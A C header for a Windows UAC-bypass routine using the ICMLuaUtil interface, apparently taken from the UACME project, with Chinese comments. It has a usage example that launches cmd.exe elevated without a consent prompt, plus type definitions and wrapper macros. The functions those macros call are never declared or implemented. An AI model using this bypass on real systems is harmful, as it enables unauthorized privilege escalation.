/*******************************************************************************
*
*  UAC Bypass via ICMLuaUtil Interface - Header File
*
*  Extracted from UACME Project (https://github.com/hfiref0x/UACME)
*  Original Author: Oddvar Moe (@api0cradle)
*  
*  用法示例:
*  
*  #include "uac_cmluautil_bypass.h"
*  
*  int main() {
*      NTSTATUS status = UACBypass_CMLuaUtil_A("C:\\Windows\\System32\\cmd.exe");
*      
*      if (NT_SUCCESS(status)) {
*          printf("绕过成功!\n");
*      }
*      
*      return 0;
*  }
*
*******************************************************************************/

#ifndef _UAC_CMLUAUTIL_BYPASS_H_
#define _UAC_CMLUAUTIL_BYPASS_H_

#pragma once

#include <windows.h>

//=============================================================================
// 类型定义
//=============================================================================

#ifndef NTSTATUS
typedef LONG NTSTATUS;
#endif

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#endif

#ifndef STATUS_ACCESS_DENIED
#define STATUS_ACCESS_DENIED ((NTSTATUS)0xC0000022L)
#endif


//=============================================================================
// 便捷宏定义
//=============================================================================

// 检查是否成功
#ifndef NT_SUCCESS
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)
#endif

// 简化调用的宏（自动选择 Unicode 或 ANSI 版本）
#ifdef UNICODE
    #define UAC_BYPASS(exe) UACBypass_CMLuaUtil(exe)
    #define UAC_BYPASS_EX(exe, params, dir, show) UACBypass_CMLuaUtil_Ex(exe, params, dir, show)
#else
    #define UAC_BYPASS(exe) UACBypass_CMLuaUtil_A(exe)
    #define UAC_BYPASS_EX(exe, params, dir, show) UACBypass_CMLuaUtil_Ex_A(exe, params, dir, show)
#endif

#endif // _UAC_CMLUAUTIL_BYPASS_H_
